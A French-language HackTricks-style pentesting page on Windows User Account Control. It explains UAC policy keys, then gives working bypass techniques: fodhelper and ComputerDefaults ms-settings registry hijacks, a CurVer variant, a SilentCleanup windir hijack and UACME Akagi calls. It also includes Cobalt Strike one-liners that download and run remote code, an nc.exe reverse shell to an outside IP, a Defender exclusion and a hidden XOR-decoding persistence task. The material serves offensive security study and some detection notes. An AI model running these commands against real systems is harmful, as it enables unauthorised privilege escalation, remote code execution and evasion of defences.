# <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - Contrôle de compte d’utilisateur

{{#include ../../banners/hacktricks-training.md}}

## UAC

[Le contrôle de compte d’utilisateur (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) est une fonctionnalité qui affiche une **demande de consentement pour les activités nécessitant des privilèges élevés**. Les applications ont différents niveaux d’`integrity`, et un programme doté d’un **niveau élevé** peut effectuer des tâches qui **pourraient potentiellement compromettre le système**. Lorsque l’UAC est activé, les applications et les tâches **s’exécutent toujours dans le contexte de sécurité d’un compte non administrateur** , sauf si un administrateur autorise explicitement ces applications ou tâches à accéder au système avec des privilèges d’administrateur. Il s’agit d’une fonctionnalité pratique qui protège les administrateurs contre les modifications involontaires, mais qui n’est pas considérée comme une frontière de sécurité.<sup>[[2]](#references)</sup>

Pour en savoir plus sur les niveaux d’intégrité :


{{#ref}}
../windows-local-privilege-escalation/integrity-levels.md
{{#endref}}

Lorsque l’UAC est activé, un utilisateur administrateur reçoit deux jetons : un jeton d’utilisateur standard, qui permet d’effectuer les opérations courantes avec un niveau d’intégrité moyen, et un autre doté des privilèges d’administrateur.

Cette [page](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) explique en détail le fonctionnement de l’UAC et décrit le processus d’ouverture de session, l’expérience utilisateur, ainsi que l’architecture de l’UAC.<sup>[[2]](#references)</sup> Les administrateurs peuvent utiliser des stratégies de sécurité pour configurer le fonctionnement de l’UAC selon les besoins de leur organisation, au niveau local (avec secpol.msc), ou configurer les paramètres et les déployer au moyen d’objets de stratégie de groupe (GPO) dans un environnement de domaine Active Directory. Les différents paramètres sont expliqués en détail [ici](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings). Il existe 10 paramètres de stratégie de groupe configurables pour l’UAC. Le tableau suivant fournit des précisions :

| Paramètre de stratégie de groupe                                                                                                                                                                                                                                                                                                                                                           | Clé de Registre                | Paramètre par défaut                                              |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | --------------------------- | ------------------------------------------------------------ |
| [Contrôle de compte d’utilisateur : mode Approbation administrateur pour le compte Administrateur intégré](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-admin-approval-mode-for-the-built-in-administrator-account)                                                                                                           | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\FilterAdministratorToken`   | `0` (Désactivé)                                             |
| [Contrôle de compte d’utilisateur : comportement de l’invite d’élévation pour les administrateurs en mode Approbation administrateur](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-administrators-in-admin-approval-mode)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` | `5` (Demander le consentement pour les fichiers binaires non Windows sur le Bureau sécurisé) |
| [Contrôle de compte d’utilisateur : comportement de l’invite d’élévation pour les utilisateurs standard](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-standard-users)                                                                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorUser`  | `1` (Demander les informations d’identification sur le Bureau sécurisé)         |
| [Contrôle de compte d’utilisateur : détecter les installations d’applications et demander une élévation](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-detect-application-installations-and-prompt-for-elevation)                                                                                                 | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableInstallerDetection`   | `1` (Activé ; désactivé par défaut dans l’édition Enterprise)           |
| [Contrôle de compte d’utilisateur : n’élever que les exécutables signés et validés](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-executables-that-are-signed-and-validated)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ValidateAdminCodeSignatures` | `0` (Désactivé)                                             |
| [Contrôle de compte d’utilisateur : n’élever que les applications UIAccess installées dans des emplacements sécurisés](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-uiaccess-applications-that-are-installed-in-secure-locations)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableSecureUIAPaths`       | `1` (Activé)                                              |
| [Contrôle de compte d’utilisateur : exécuter tous les administrateurs en mode Approbation administrateur](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-run-all-administrators-in-admin-approval-mode)                                                                                                                            | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableLUA`                  | `1` (Activé)                                              |
| [Contrôle de compte d’utilisateur : autoriser les applications UIAccess à demander une élévation sans utiliser le Bureau sécurisé](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-allow-uiaccess-applications-to-prompt-for-elevation-without-using-the-secure-desktop)                                   | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableUIADesktopToggle`     | `0` (Désactivé)                                             |
| [Contrôle de compte d’utilisateur : basculer vers le Bureau sécurisé lors d’une demande d’élévation](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-switch-to-the-secure-desktop-when-prompting-for-elevation)                                                                               | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\PromptOnSecureDesktop`      | `1` (Activé)                                              |
| [Contrôle de compte d’utilisateur : virtualiser les échecs d’écriture dans les fichiers et le Registre vers des emplacements propres à chaque utilisateur](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-virtualize-file-and-registry-write-failures-to-per-user-locations)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableVirtualization`       | `1` (Activé)                                              |

### <span class="translation-source-anchor" id="policies-for-installing-software-on-windows"></span>Stratégies d’installation de logiciels sous Windows

Les **stratégies de sécurité locales** (« secpol.msc » sur la plupart des systèmes) sont configurées par défaut pour **empêcher les utilisateurs non administrateurs d’installer des logiciels**. Cela signifie que même si un utilisateur non administrateur peut télécharger le programme d’installation de votre logiciel, il ne pourra pas l’exécuter sans compte administrateur.

### <span class="translation-source-anchor" id="registry-keys-to-force-uac-to-ask-for-elevation"></span>Clés de Registre pour forcer l’UAC à demander une élévation

En tant qu’utilisateur standard sans droits d’administration, vous pouvez faire en sorte que le compte « standard » **soit invité par l’UAC à fournir des informations d’identification** lorsqu’il tente d’effectuer certaines actions. Cette action nécessite de modifier certaines **clés de Registre**, ce qui requiert des droits d’administration, sauf en cas de **contournement de l’UAC** ou si l’attaquant est déjà connecté en tant qu’administrateur.

Même si l’utilisateur appartient au groupe **Administrateurs** , ces modifications l’obligent à **saisir à nouveau les identifiants de son compte** pour effectuer des actions administratives.

**En pratique, cette méthode n’est utile que si vous disposez déjà d’un jeton élevé, d’un contournement de l’UAC ou d’une mauvaise configuration qui vous permet de modifier ces clés ; sinon, l’écriture dans le Registre elle-même est bloquée.**

Les clés et entrées de Registre à modifier sont les suivantes (avec leurs valeurs par défaut entre parenthèses) :

- `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System`:
  - `ConsentPromptBehaviorUser` = 1 (3)
  - `ConsentPromptBehaviorAdmin` = 1 (5)
  - `PromptOnSecureDesktop` = 1 (1)

Cette opération peut également être effectuée manuellement à l’aide de l’outil Stratégie de sécurité locale. Une fois les paramètres modifiés, les opérations administratives invitent l’utilisateur à saisir de nouveau ses identifiants.

### <span class="translation-source-anchor" id="note"></span>Remarque

**Le contrôle de compte d’utilisateur n’est pas une frontière de sécurité.** Par conséquent, les utilisateurs standard ne peuvent pas sortir de leur compte et obtenir des droits d’administrateur sans exploiter une vulnérabilité d’élévation de privilèges locale.

### <span class="translation-source-anchor" id="ask-for-full-computer-access-to-a-user"></span>Demander à un utilisateur un « accès complet à l’ordinateur »

```powershell
hostname | Set-Clipboard
Enable-PSRemoting -SkipNetworkProfileCheck -Force

cd C:\Users\hacedorderanas\Desktop
New-PSSession -Name "Case ID: 1527846" -ComputerName hostname
Enter-PSSession -ComputerName hostname
```

### <span class="translation-source-anchor" id="uac-privileges"></span>Privilèges UAC

- Le mode protégé d’Internet Explorer utilise des contrôles d’intégrité pour empêcher les processus de niveau d’intégrité élevé (comme les navigateurs Web) d’accéder aux données de faible niveau d’intégrité (comme le dossier des fichiers Internet temporaires). Pour ce faire, le navigateur est exécuté avec un jeton de faible intégrité. Lorsque le navigateur tente d’accéder à des données stockées dans la zone de faible intégrité, le système d’exploitation vérifie le niveau d’intégrité du processus et autorise l’accès en conséquence. Cette fonctionnalité contribue à empêcher les attaques par exécution de code à distance d’accéder aux données sensibles du système.
- Lorsqu’un utilisateur ouvre une session Windows, le système crée un jeton d’accès qui contient une liste des privilèges de l’utilisateur. Les privilèges sont définis comme la combinaison des droits et des capacités d’un utilisateur. Le jeton contient également une liste des informations d’identification de l’utilisateur, qui sont utilisées pour authentifier celui-ci auprès de l’ordinateur et des ressources du réseau.

### <span class="translation-source-anchor" id="autoadminlogon"></span>Ouverture de session automatique

Pour configurer Windows afin qu’un utilisateur spécifique ouvre automatiquement une session au démarrage, définissez la **clé de registre `AutoAdminLogon`**. Cette option est utile dans les environnements de bornes interactives ou à des fins de test. Utilisez-la uniquement sur des systèmes sécurisés, car le mot de passe est exposé dans le registre.

Définissez les clés suivantes à l’aide de l’Éditeur du Registre ou de `reg add` :

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`:
  - `AutoAdminLogon` = 1
  - `DefaultUsername` = nom d’utilisateur
  - `DefaultPassword` = mot de passe

Pour rétablir le comportement normal à l’ouverture de session, définissez `AutoAdminLogon` sur 0.

## <span class="translation-source-anchor" id="uac-bypass"></span>Contournement de l’UAC

> [!TIP]
> Notez que si vous avez un accès graphique à la victime, le contournement de l’UAC est très simple : il suffit de cliquer sur « Oui » lorsque l’invite UAC apparaît

Le contournement de l’UAC est nécessaire dans la situation suivante : **l’UAC est activé, votre processus s’exécute dans un contexte d’intégrité moyenne et votre utilisateur appartient au groupe des administrateurs**.

Il est important de noter qu’il est **beaucoup plus difficile de contourner l’UAC lorsque son niveau de sécurité est le plus élevé (Toujours) que lorsqu’il est réglé sur l’un des autres niveaux (Par défaut).**

### <span class="translation-source-anchor" id="fast-triage-from-a-medium-integrity-shell"></span>Triage rapide depuis un shell à intégrité moyenne

Avant de tenter un contournement, vérifiez que vous êtes dans le bon scénario et associez la version de l’hôte aux méthodes dont le fonctionnement est connu :

```powershell
whoami /groups
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v PromptOnSecureDesktop
powershell -c "Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' | select ProductName,DisplayVersion,CurrentBuild,UBR"
schtasks /Query /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
```

Remarques pratiques :
- Si `EnableLUA=0`, aucun contournement n’est nécessaire : tout jeton d’administrateur peut demander directement un niveau d’intégrité élevé.
- `ConsentPromptBehaviorAdmin=2` ou `5` correspond au scénario courant pour les contournements par élévation automatique ou fondés sur COM.
- `Always Notify` rend la tâche plus difficile, mais vous devriez tout de même tester la version exacte au lieu de supposer que cela échouera : UACME suit encore certaines méthodes `AlwaysNotify compatible` sur les versions modernes de Windows.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="uac-disabled"></span>UAC désactivé

Si l’UAC est déjà désactivé (`ConsentPromptBehaviorAdmin` vaut **`0`**), vous pouvez **exécuter un shell inversé avec des privilèges d’administrateur** (niveau d’intégrité élevé) à l’aide d’une commande comme :

```bash
#Put your reverse shell instead of "calc.exe"
Start-Process powershell -Verb runAs "calc.exe"
Start-Process powershell -Verb runAs "C:\Windows\Temp\nc.exe -e powershell 10.10.14.7 4444"
```

#### <span class="translation-source-anchor" id="uac-bypass-with-token-duplication"></span>Contournement de l’UAC par duplication de jeton

- [https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/](https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/)
- [https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html](https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html)

### <span class="translation-source-anchor" id="local-rpc--reusable-debug-object"></span>RPC local + objet de débogage réutilisable

L’interface RPC locale AppInfo `201ef99a-7fa0-444c-9399-19ba84f12a1a` peut créer un processus avec le débogage activé. Les processus créés avec le débogage sur le même thread partagent l’objet de débogage du thread ; un événement de débogage de création fournit un handle de processus avec un accès complet, même lorsque le résultat RPC lui-même n’accorde qu’un accès limité. La réutilisation de l’objet de débogage devient ainsi une primitive UAC pour un membre du groupe Administrateurs avec un niveau d’intégrité moyen.<sup>[[11]](#references)[[12]](#references)</sup>

Une chaîne d’exploitation pratique est la suivante :<sup>[[11]](#references)[[12]](#references)</sup>

1. Appelez la méthode RPC locale (directement ou via `NdrAsyncClientCall`) pour créer un processus sacrifiable non élevé avec le débogage activé.
2. Interrogez `ProcessDebugObjectHandle` avec `NtQueryInformationProcess`, détachez l’objet avec `NtRemoveProcessDebug`, conservez-le, puis terminez le processus sacrifiable.
3. Utilisez la même interface RPC pour créer un processus approuvé à élévation automatique, puis associez l’objet sauvegardé au thread appelant via `DbgUiSetThreadDebugObject`.
4. Appelez `WaitForDebugEvent` et récupérez le handle de processus de `CREATE_PROCESS_DEBUG_EVENT` ; dupliquez-le avec `NtDuplicateObject` avant de poursuivre.
5. Fournissez le handle dupliqué à `UpdateProcThreadAttribute(PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, ...)` et lancez la charge utile avec une structure d’informations de démarrage étendue. Cela réutilise le contexte du processus élevé et donne également au processus enfant une relation parentale d’apparence légitime.

Recherchez la séquence courte plutôt que seulement le binaire à élévation automatique : création de processus par RPC local AppInfo, interrogations de `ProcessDebugObjectHandle`, détachement/réattachement du débogueur, événement de débogage de création immédiat, duplication de handle, et un processus enfant dont le parent enregistré ne correspond pas au processus ayant exécuté les API de création.<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="very-basic-uac-bypass-full-file-system-access"></span>Contournement UAC **très** basique (accès complet au système de fichiers)

Si vous disposez d’un shell avec un utilisateur membre du groupe Administrateurs, vous pouvez **monter le partage C$** via SMB (système de fichiers) sur un nouveau disque local et vous aurez **accès à tout le contenu du système de fichiers** (même au dossier personnel de l’administrateur).

> [!WARNING]
> **On dirait que cette astuce ne fonctionne plus**

```bash
net use Z: \\127.0.0.1\c$
cd C$

#Or you could just access it:
dir \\127.0.0.1\c$\Users\Administrator\Desktop
```

### <span class="translation-source-anchor" id="uac-bypass-with-cobalt-strike"></span>Contournement de l’UAC avec Cobalt Strike

Les techniques Cobalt Strike ne fonctionneront que si l’UAC n’est pas réglé sur son niveau de sécurité maximal

```bash
# UAC bypass via token duplication
elevate uac-token-duplication [listener_name]
# UAC bypass via service
elevate svc-exe [listener_name]

# Bypass UAC with Token Duplication
runasadmin uac-token-duplication powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
# Bypass UAC with CMSTPLUA COM interface
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
```

**Empire** et **Metasploit** proposent également plusieurs modules pour **contourner** l’**UAC**.

### <span class="translation-source-anchor" id="elevated-com-interfaces-icmluautil--cmstplua"></span>Interfaces COM élevées (`ICMLuaUtil` / `CMSTPLUA`)

Les objets COM à élévation automatique restent un vecteur UAC pratique dans les versions modernes. `ICMLuaUtil` est toujours répertorié par UACME comme fonctionnel dans les branches actuelles de Windows, et les outils offensifs continuent d’adapter `CMSTPLUA` en combinant un processus de bureau interactif, une exécution 64 bits et parfois une usurpation du PEB/processus avant d’invoquer le moniker d’élévation COM.<sup>[[3]](#references)</sup>

Conseils pratiques :
- Privilégiez un processus **64 bits** dans la **session interactive** de l’utilisateur (généralement `explorer.exe` ou l’un de ses processus enfants).
- Si un shell brut échoue, réessayez avec une implémentation BOF / UACME plutôt qu’un simple wrapper `CreateProcess`.
- Attendez-vous à ce que le processus enfant soit exécuté dans un **processus distinct avec élévation de privilèges** ; de nombreux BOF n’élèvent pas le beacon actuel sur place.

### <span class="translation-source-anchor" id="krbuacbypass"></span>Contournement de KRBUAC

Documentation et outil dans [https://github.com/wh0amitz/KRBUACBypass](https://github.com/wh0amitz/KRBUACBypass)

### <span class="translation-source-anchor" id="uac-bypass-exploits"></span>Exploits de contournement de l’UAC

[**UACME**](https://github.com/hfiref0x/UACME) est un ensemble de techniques de contournement de l’UAC. Compilez-le avec Visual Studio ou MSBuild ; la compilation crée plusieurs exécutables (par exemple, `Source\Akagi\output\x64\Debug\Akagi.exe`) : sélectionnez donc la méthode adaptée à la version cible.<sup>[[3]](#references)</sup>\
Attention : certains contournements lancent des programmes ou des invites visibles susceptibles d’alerter l’utilisateur.<sup>[[3]](#references)</sup>

UACME indique la **version de build à partir de laquelle chaque technique a commencé à fonctionner**.<sup>[[3]](#references)</sup> Vous pouvez rechercher une technique qui concerne vos versions :

```powershell
PS C:\> [environment]::OSVersion.Version

Major  Minor  Build  Revision
-----  -----  -----  --------
10     0      14393  0
```

Vous pouvez également obtenir la version de Windows `1607` à partir des numéros de build sur [cette page](https://en.wikipedia.org/wiki/Windows_10_version_history).

Une méthode pratique consiste à d’abord **évaluer la build de l’hôte**, puis à lancer uniquement la méthode correspondante :

```cmd
python main.py --scan uac
Akagi64.exe 33 C:\Windows\System32\cmd.exe
```

- `WinPwnage` compare rapidement la build locale aux méthodes UAC qu’il connaît, ce qui permet d’écarter rapidement les PoC inopérantes.<sup>[[4]](#references)</sup>
- `UACME` reste le meilleur catalogue public pour associer un contournement à une build précise. La version 3.7.1 a ajouté les méthodes 83 à 85, tandis que la version précédente a retesté les méthodes existantes sous **Windows 11 25H2** ; vérifiez à nouveau le tableau des méthodes et les notes de version plutôt que de supposer qu’une ancienne PoC fonctionne toujours sans modification.<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="always-notify-capable-wnfuiaccess-chains-uacme-371"></span>Chaînes WNF/UIAccess compatibles avec Always Notify (UACME 3.7.1)

`Always Notify` ne supprime pas toutes les possibilités de contournement de l’UAC. UACME 3.7.1 implémente trois nouvelles méthodes x64 qui combinent un état d’environnement/protocole contrôlé par l’utilisateur avec le comportement d’une tâche planifiée avec élévation de privilèges ou de UIAccess, et les indique toutes comme `AlwaysNotify compatible` :<sup>[[3]](#references)[[9]](#references)</sup>

- **83 — UnifiedConsent :** redirigez `SystemRoot` afin que le déclenchement WNF amène `\Microsoft\Windows\ConsentUX\UnifiedConsent\UnifiedConsentSyncTask` à faire charger latéralement `unifiedconsent.dll` par le processus `taskhostw.exe` avec élévation de privilèges. UACME la répertorie à partir de Windows 10 build 19041.
- **84 — TabTip :** appliquez la même primitive de variable d’environnement à UIAccess `TabTip.exe`, qui charge `windows.storage.dll`, `ApplicationTargetedFeatureDatabase.dll` ou `rsaenh.dll`, selon la build, puis basculez depuis le contexte UIAccess à intégrité élevée obtenu. UACME la répertorie à partir de Windows 8.1 / Server 2016.
- **85 — Narrator :** détournez le protocole `feedback-hub` propre à l’utilisateur, pilotez Narrator avec `Alt+CapsLock+F`, puis lancez une copie modifiable de `osk.exe` qui charge latéralement `OskSupport.dll`. Cette méthode nécessite un bureau interactif et est répertoriée à partir de Windows 10 1809 / Server 2019.

Après avoir compilé les unités de charge utile et Akagi comme indiqué dans la documentation d’UACME, invoquez le numéro de la méthode correspondante (la commande facultative est `cmd.exe` par défaut) :

```cmd
Akagi64.exe 83 C:\Windows\System32\cmd.exe
Akagi64.exe 84 C:\Windows\System32\cmd.exe
Akagi64.exe 85 C:\Windows\System32\cmd.exe
```

Les méthodes 84 et 85 dépendent de UIAccess et d’une interaction avec le bureau ; ne vous attendez donc pas à ce qu’elles fonctionnent telles quelles depuis la session 0 ou un shell de service non interactif. Les trois méthodes manipulent l’état de l’environnement/protocole et déposent des DLL ; inspectez l’implémentation et supprimez ces artefacts après les tests.<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="quick-assist-webview2-loader-override-always-notify"></span>Contournement du chargeur WebView2 de Quick Assist (Toujours m’avertir)

Avec l’UAC classique, l’interface signée UIAccess `QuickAssist.exe` peut démarrer sans invite de consentement, même avec le paramètre **Toujours m’avertir**. Son chargeur WebView2 accepte le `HKCU\Software\Policies\Microsoft\Edge\WebView2\BrowserExecutableFolder` de remplacement par utilisateur, avec une valeur de chaîne `QuickAssist.exe` pointant vers le dossier choisi. Si ce dossier contient une DLL malveillante à l’emplacement `EBWebView\x64\EmbeddedBrowserWebView.dll` (ou `x86` pour une version 32 bits), la DLL se charge dans le processus UIAccess à intégrité élevée. Il ne s’agit **pas encore d’un jeton administrateur** : pour obtenir des privilèges d’administrateur, prenez le contrôle d’un processus existant à intégrité élevée doté d’une fenêtre sur le même bureau, ou démarrez une tâche élevée accessible qui en crée un, en utilisant le [flux de travail UIAccess de détournement de fenêtre et de handle de processus](../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md#why-uiaccess-enables-an-admin-protection-escape).<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup>

La preuve de concept d’origine regroupe la DLL WebView2 et la ressource de version, écrit le remplacement temporaire, lance `ms-quick-assist:`, puis supprime ses fichiers temporaires. Compilez la preuve de concept et sa DLL d’exemple, puis testez-les depuis une session client interactive où Quick Assist et WebView2 sont installés ; la méthode **81** d’UACME constitue une autre implémentation. Ne partez pas du principe que cela fonctionne sur les versions actuelles d’**Administrator Protection** : Microsoft a modifié les lancements UIAccess pour qu’ils utilisent un jeton shadow-admin filtré, supprimant ainsi la condition préalable du profil utilisateur partagé pour ce remplacement du chargeur.<sup>[[17]](#references)[[3]](#references)[[19]](#references)</sup>

```cmd
QuickAssist_UAC_Bypass.exe OskSupport.dll
```

### <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack"></span>Contournement de l’UAC – fodhelper.exe (détournement du Registre)

Le binaire de confiance `fodhelper.exe` est élevé automatiquement sur les versions modernes de Windows. Lorsqu’il est lancé, il interroge le chemin de Registre propre à l’utilisateur ci-dessous sans valider le verbe `DelegateExecute`. Y placer une commande permet à un processus de niveau d’intégrité moyen (l’utilisateur appartient au groupe Administrateurs) de lancer un processus de niveau d’intégrité élevé sans invite UAC.

Chemin de Registre interrogé par fodhelper :
```text
HKCU\Software\Classes\ms-settings\Shell\Open\command
```

<details>
<summary>Étapes PowerShell (définissez votre charge utile, puis déclenchez-la)</summary>

```powershell
# Optional: from a 32-bit shell on 64-bit Windows, spawn a 64-bit PowerShell for stability
C:\\Windows\\sysnative\\WindowsPowerShell\\v1.0\\powershell -nop -w hidden -c "$PSVersionTable.PSEdition"

# 1) Create the vulnerable key and values
New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force | Out-Null

# 2) Set default command to your payload (example: reverse shell or cmd)
# Replace <BASE64_PS> with your base64-encoded PowerShell (or any command)
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "powershell -ExecutionPolicy Bypass -WindowStyle Hidden -e <BASE64_PS>" -Force

# 3) Trigger auto-elevation
Start-Process -FilePath "C:\\Windows\\System32\\fodhelper.exe"

# 4) (Recommended) Cleanup
Remove-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open" -Recurse -Force
```

</details>
Notes:
- Fonctionne lorsque l’utilisateur actuel appartient au groupe Administrateurs et que le niveau de l’UAC est défini par défaut ou de manière permissive (pas sur « Toujours m’avertir » avec des restrictions supplémentaires).
- Utilisez le chemin `sysnative` pour démarrer PowerShell 64 bits depuis un processus 32 bits sur Windows 64 bits.
- La charge utile peut être n’importe quelle commande (PowerShell, cmd ou chemin d’un fichier EXE). Évitez les interfaces qui affichent des invites pour rester discret.

#### <span class="translation-source-anchor" id="computerdefaultsexe-trigger-for-the-same-ms-settings-handler"></span>Déclenchement par `ComputerDefaults.exe` du même gestionnaire `ms-settings`

`ComputerDefaults.exe` résout la même association `ms-settings\Shell\Open\command` propre à l’utilisateur que `fodhelper.exe`.<sup>[[13]](#references)[[14]](#references)</sup> Après avoir défini la commande par défaut et la valeur `DelegateExecute` vide ci-dessus, utilisez `Start-Process "$env:WINDIR\System32\ComputerDefaults.exe"` comme déclencheur alternatif ; ne répétez pas la configuration du Registre.<sup>[[13]](#references)[[14]](#references)</sup> Les prérequis relatifs à l’administrateur de niveau d’intégrité moyen et à la stratégie UAC indiqués ci-dessus dans les notes sur `fodhelper.exe` s’appliquent toujours.<sup>[[2]](#references)[[3]](#references)</sup> UACME répertorie ce déclencheur depuis Windows 10 RS4 (build 17134) ; vérifiez donc qu’il fonctionne sur la build ciblée.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="curverextension-hijack-variant-hkcu-only"></span>Variante de détournement CurVer/extension (HKCU uniquement)

Des échantillons récents qui abusent de `fodhelper.exe` évitent `DelegateExecute` et **redirigent plutôt le ProgID `ms-settings`** au moyen de la valeur `CurVer` propre à l’utilisateur. Le binaire élevé automatiquement résout toujours le gestionnaire dans `HKCU` ; aucun jeton administrateur n’est donc nécessaire pour créer les clés :<sup>[[5]](#references)</sup>

```powershell
# Point ms-settings to a custom extension (.thm) and map that extension to our payload
New-Item -Path "HKCU:\Software\Classes\.thm\Shell\Open" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\.thm\Shell\Open\command" -Name "(default)" -Value "C:\\ProgramData\\rKXujm.exe" -Force | Out-Null
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings" -Name "CurVer" -Value ".thm" -Force

Start-Process "C:\\Windows\\System32\\fodhelper.exe"   # auto-elevates and runs rKXujm.exe
```

Une fois les privilèges élevés obtenus, les logiciels malveillants **désactivent souvent les prochaines invites** en définissant `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` sur `0`, puis appliquent d’autres techniques d’évasion défensive (par exemple, `Add-MpPreference -ExclusionPath C:\ProgramData`) et recréent un mécanisme de persistance pour s’exécuter avec un niveau d’intégrité élevé. Une tâche de persistance typique stocke sur disque un **script PowerShell chiffré par XOR** , puis le décode et l’exécute en mémoire toutes les heures :<sup>[[5]](#references)</sup>

```powershell
schtasks /create /sc hourly /tn "OneDrive Startup Task" /rl highest /tr "cmd /c powershell -w hidden $d=[IO.File]::ReadAllBytes('C:\ProgramData\VljE\zVJs.ps1');$k=[Text.Encoding]::UTF8.GetBytes('Q');for($i=0;$i -lt $d.Length;$i++){$d[$i]=$d[$i]-bxor$k[$i%$k.Length]};iex ([Text.Encoding]::UTF8.GetString($d))"
```

Cette variante supprime toujours le programme déposé et ne laisse que les charges utiles préparées. La détection repose donc sur la surveillance du **détournement de `CurVer`**, de la modification de `ConsentPromptBehaviorAdmin`, de la création d’exclusions Defender ou de tâches planifiées qui déchiffrent du code PowerShell en mémoire.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="uac-bypass-via-silentcleanup-task-hkcuenvironmentwindir"></span>Contournement de l’UAC via la tâche `SilentCleanup` (`HKCU\Environment\windir`)

`SilentCleanup` lance `cleanmgr.exe` avec les privilèges les plus élevés et développe `%windir%` à partir de l’environnement de l’utilisateur. Si vous contrôlez `HKCU\Environment\windir`, vous pouvez rediriger cette expansion vers une commande arbitraire et obtenir un niveau d’intégrité élevé sans boîte de dialogue de consentement.<sup>[[8]](#references)</sup> Cette méthode mérite encore d’être testée sur les versions récentes car UACME maintient cette technique active et le suivi récent des problèmes indique que Windows 11 24H2 pourrait ne nécessiter que de légers ajustements des guillemets.<sup>[[3]](#references)</sup>

```cmd
reg add "HKCU\Environment" /v windir /d "cmd.exe /c start powershell.exe" /f
schtasks /Run /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
reg delete "HKCU\Environment" /v windir /f
```

Si, sur cette build, la tâche place le chemin entre guillemets, réessayez avec une charge utile se terminant par un guillemet (par exemple `cmd.exe"`). Après les tests, supprimez toujours `HKCU\Environment\windir`.

#### <span class="translation-source-anchor" id="more-uac-bypass"></span>Autres contournements de l’UAC

De nombreux contournements classiques de l’UAC qui exploitent les flux de l’interface utilisateur, les objets COM ou les interactions avec le bureau nécessitent une **session interactive complète** avec la victime ; un shell `nc.exe` classique ou un service exécuté dans la **Session 0** ne suffit souvent pas.

Vous pouvez souvent résoudre ce problème à l’aide d’une session **meterpreter** . Migrez vers un **processus** dont la valeur de **Session** est égale à **1** :

